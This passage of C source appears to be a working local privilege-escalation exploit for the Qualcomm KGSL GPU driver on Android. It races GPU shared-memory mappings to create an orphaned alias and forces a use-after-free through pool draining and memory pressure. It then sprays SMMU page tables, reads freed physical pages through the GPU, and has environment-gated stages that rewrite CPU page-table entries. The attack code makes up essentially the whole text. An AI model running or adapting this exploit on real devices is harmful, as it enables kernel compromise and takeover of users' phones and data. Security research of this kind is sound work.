    if (s4_set_cpu_pte(pa0, &wrote)) printf("[!] restore write failed\n");
    s4_tlb_flush_va(wva);
    s4_faulted = 0;
    if (sigsetjmp(s4_jmp, 1) == 0)
        printf("[F] RESTORE WVA reads %08x (expect %08x)\n",
               *(volatile uint32_t *)wva, MAG0(h_l3.w, h_l3.j));
    else
        printf("[!] CPU fault during restore check\n");

    s3_restore_all();
    park_forever("stage4 complete");
}

struct shared { volatile int go, done; long vchild; int errchild; };

static int g_race_id;
static void *thread_map(void *arg) {
    void *v = svmmap(g_race_id, ESIZE, arg, 1);
    return v;
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (getenv("NW")) { int v = atoi(getenv("NW")); if (v > 0 && v <= SPRAY_MAX_W) nw = v; }
    if (getenv("NJ")) { int v = atoi(getenv("NJ")); if (v > 0 && v <= SPRAY_MAX_J) nj = v; }
    fd = open("/dev/kgsl-3d0", O_RDWR|O_CLOEXEC);
    printf("[*] kgsl fd=%d errno=%d\n", fd, errno);
    if (fd < 0) return 1;

    struct kgsl_drawctxt_create cc = { .flags = 0x00001812 };
    if (ioctl(fd, IOCTL_CTXT_CREATE, &cc)) { printf("[!] ctx: %s\n", strerror(errno)); return 1; }
    ctx = cc.drawctxt_id;

    struct kgsl_gpumem_alloc_id a = { .size = 0x10000 };
    if (ioctl(fd, IOCTL_PMEM_ALLOC_ID, &a)) { printf("[!] cmd alloc\n"); return 1; }
    cid = a.id; cgpu = a.gpuaddr;
    cmd = mmap(NULL, 0x10000, PROT_READ|PROT_WRITE, MAP_SHARED, fd, (off_t)cid<<12);
    if (cmd == MAP_FAILED) { printf("[!] cmd mmap\n"); return 1; }
    memset(cmd, 0, 0x10000);

    memset(&a, 0, sizeof a); a.size = 0x1000;
    if (ioctl(fd, IOCTL_PMEM_ALLOC_ID, &a)) { printf("[!] mark alloc\n"); return 1; }
    mgpu = a.gpuaddr;
    mark = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE, MAP_SHARED, fd, (off_t)a.id<<12);
    if (mark == MAP_FAILED) { printf("[!] mark mmap\n"); return 1; }
    mark[0] = 0;

    struct kgsl_gpuobj_alloc sc = { .size = 0x200000, .flags = USE_CPU_MAP, .va_len = 0x200000 };
    if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &sc)) { printf("[!] scratch alloc\n"); return 1; }
    scratch = svmmap(sc.id, 0x200000, NULL, 0);
    if (scratch == MAP_FAILED) { printf("[!] scratch mmap\n"); return 1; }
    memset(scratch, 0, 0x200000);
    { struct kgsl_gpuobj_info si = { .id = sc.id }; ioctl(fd, IOCTL_GPUOBJ_INFO, &si); scg = si.gpuaddr; }
    printf("[*] scratch gpu=0x%llx cpu=%p\n", (unsigned long long)scg, scratch);

    struct kgsl_gpuobj_alloc sa = { .size = ESIZE, .flags = USE_CPU_MAP, .va_len = ESIZE };
    if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &sa)) { printf("[!] gpuobj alloc\n"); return 1; }
    unsigned id = sa.id;

    void *v1 = svmmap(id, ESIZE, NULL, 0);
    if (v1 == MAP_FAILED) { printf("[!] v1\n"); return 1; }
    void *m = mremap(v1, ESIZE, 0x1000, 0);
    if (m != MAP_FAILED) v1 = m;
    svmmap(id, ESIZE, (void*)PRE, 1);

    struct shared *sh = mmap(NULL, sizeof(*sh), PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    sh->go = sh->done = 0; sh->vchild = -1; sh->errchild = 0;
    if (getenv("THREADS")) {
        g_race_id = id;
        pthread_t t1, t2;
        pthread_create(&t1, NULL, thread_map, (void*)XP);
        pthread_create(&t2, NULL, thread_map, (void*)XC);
        pthread_join(t1, NULL); pthread_join(t2, NULL);
    } else if (getenv("SERIAL")) {
        void *vp = svmmap(id, ESIZE, (void*)XP, 1);
        printf("[*] serial parent map=%p errno=%d\n", vp, errno);
        pid_t p2 = fork();
        if (p2 == 0) {
            void *v = svmmap(id, ESIZE, (void*)XC, 1);
            sh->vchild = (long)v; sh->errchild = errno;
            _exit(0);
        }
        waitpid(p2, NULL, 0);
        printf("[*] serial child map=%ld errno=%d\n", sh->vchild, sh->errchild);
    } else {
    pid_t pid = fork();
    if (pid == 0) {
        __sync_fetch_and_add(&sh->go, 1);
        while (sh->go < 2) sched_yield();
        int delay = getenv("RACE_DELAY") ? atoi(getenv("RACE_DELAY")) : 0;
        for (volatile int i=0;i<delay;i++);
        void *v = svmmap(id, ESIZE, (void*)XC, 1);
        sh->vchild = (long)v; sh->errchild = errno; sh->done = 1;
        _exit(0);
    }
    __sync_fetch_and_add(&sh->go, 1);
    while (sh->go < 2) sched_yield();
    void *vpp = svmmap(id, ESIZE, (void*)XP, 1);
    printf("[*] parent map=%p errno=%d\n", vpp, errno);
    for (int i = 0; i < 400000 && !sh->done; i++) sched_yield();
    waitpid(pid, NULL, 0);
    printf("[*] child map=%ld errno=%d\n", sh->vchild, sh->errchild);
    }

    struct kgsl_gpuobj_info si = { .id = id };
    ioctl(fd, IOCTL_GPUOBJ_INFO, &si);
    uint64_t Gorph = (si.gpuaddr == XP) ? XC : XP;
    g_orphan = Gorph;   // stage-2 ALIAS() macro base
    printf("[1] tracked=0x%llx orphan=0x%llx\n", (unsigned long long)si.gpuaddr, (unsigned long long)Gorph);
    if (si.gpuaddr == 0) { printf("[-] race failed, exiting for retry\n"); return 2; }

    if (gpu_write32(Gorph, 0xCAFED00D, 0x51)) { printf("[-] gpu write failed, retry\n"); return 4; }
    uint32_t vv = *(volatile uint32_t *)v1;
    printf("[1v] magic via v1 = 0x%08x %s\n", vv, vv==0xCAFED00D?"OK":"MISMATCH");
    if (vv != 0xCAFED00D) { printf("[-] wrong race direction, retry\n"); return 3; }

    // pre-free telescope self-test: read page 0 back through CP_MEM_TO_MEM
    if (gpu_read8(Gorph, 0, 0x52)) park_forever("gpu read8 failed");
    cache_inval(scratch, 0x1000);
    printf("[1r] telescope page0 = %08x %08x\n", scratch[0], scratch[1]);

    // pin after the race
    { cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(0,&cs); sched_setaffinity(0,sizeof cs,&cs); }

    // SPRAY_PRE: commit all spray data pages now, before the target is freed.
    if (getenv("SPRAY_PRE")) spray_prealloc();

    // pool strategy: default = prefill; PRESSURE=1 = drain pool then force shrinker
    if (getenv("PRESSURE")) {
        if (getenv("PCACHE")) {
            const char *bf = getenv("BIGFILE") ? getenv("BIGFILE") : "/data/local/tmp/big";
            int pf = open(bf, O_RDONLY);
            if (pf >= 0) {
                size_t bs = 1 << 20; char *pb = malloc(bs);
                int rounds = getenv("PCROUNDS") ? atoi(getenv("PCROUNDS")) : 1;
                for (int r = 0; r < rounds; r++) { lseek(pf, 0, SEEK_SET); while (pb && read(pf, pb, bs) > 0) ; }
                close(pf); free(pb);
                printf("[0c] page-cache pressure: %s x%d\n", bf, rounds);
            }
        }
        static unsigned keep[1024];
        int nk = 0;
        int drain_n = getenv("DRAIN") ? atoi(getenv("DRAIN")) : PB;
        if (drain_n > 1024) drain_n = 1024;
        for (int i=0;i<drain_n;i++) { struct kgsl_gpuobj_alloc x = { .size=ESIZE, .flags=USE_CPU_MAP, .va_len=ESIZE };
            if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &x) < 0) break; keep[nk++] = x.id; }
        printf("[0d] drained pool with %d kept objects\n", nk);
        size_t press = (size_t)(getenv("PSIZE") ? atoi(getenv("PSIZE")) : 1536) << 20;
        char *pr = mmap(NULL, press, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS|MAP_NORESERVE, -1, 0);
        if (pr == MAP_FAILED) { printf("[!] pressure mmap failed: %s\n", strerror(errno)); }
        else {
            size_t tail = getenv("INTERLEAVE") ? (256UL << 20) : 0;
            size_t pre = (press > tail) ? press - tail : press;
            for (size_t i=0;i<pre;i+=0x1000) pr[i]=1;
            g_press = pr; g_press_off = pre; g_press_end = press;
            printf("[0p] touched %zu MB pressure (interleave tail %zu MB)\n", pre>>20, (press-pre)>>20);
        }
    } else {
      static unsigned pbid[PB]; int pb=0;
      for (int i=0;i<PB;i++) { struct kgsl_gpuobj_alloc x = { .size=ESIZE, .flags=USE_CPU_MAP, .va_len=ESIZE };
        if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &x) < 0) break; pbid[pb++] = x.id; }
      for (int i=0;i<pb;i++) { struct kgsl_gpuobj_free f = { .id = pbid[i] }; ioctl(fd, IOCTL_GPUOBJ_FREE, &f); }
      printf("[0] pool prefilled %d x 2MB\n", pb);
    }

    { struct kgsl_gpuobj_free ff = { .id = id }; ioctl(fd, IOCTL_GPUOBJ_FREE, &ff); }
    munmap(v1, 0x1000);
    munmap((void*)XP, ESIZE);
    munmap((void*)XC, ESIZE);
    { struct kgsl_gpuobj_info qi = { .id = id }; int qr = ioctl(fd, IOCTL_GPUOBJ_INFO, &qi); printf("[2] destroyed=%d\n", qr != 0); }

    // Force the pool shrinker to push the just-freed pages to buddy before the
    // SMMU page-table allocations begin. Combined with churn_press() inside
    // smmu_spray(), this is the design's interleaved-pressure pattern.
    churn_press(16384);  // 64 MB (uses the untouched INTERLEAVE tail)

    // force SMMU L2/L3 allocation in our own process page table
    if (getenv("SPRAY_PRE")) spray_bind();
    else smmu_spray();

    // read all 512 orphan pages (2 MiB) through the GPU aliases
    printf("[R] reading 512 orphan pages (2 MiB) through the aliases...\n");
    if (read_orphan_pages(Gorph, 512)) park_forever("orphan read failed");

    classify_orphans();

    if (getenv("STAGE4")) run_stage4();         // env-gated, dormant by default
    else if (getenv("STAGE3")) run_stage3();    // env-gated, dormant by default
    else if (getenv("STAGE2")) run_stage2();    // dormant by default, unchanged

    park_forever("STAGE1 calibration complete");
    return 0;
}
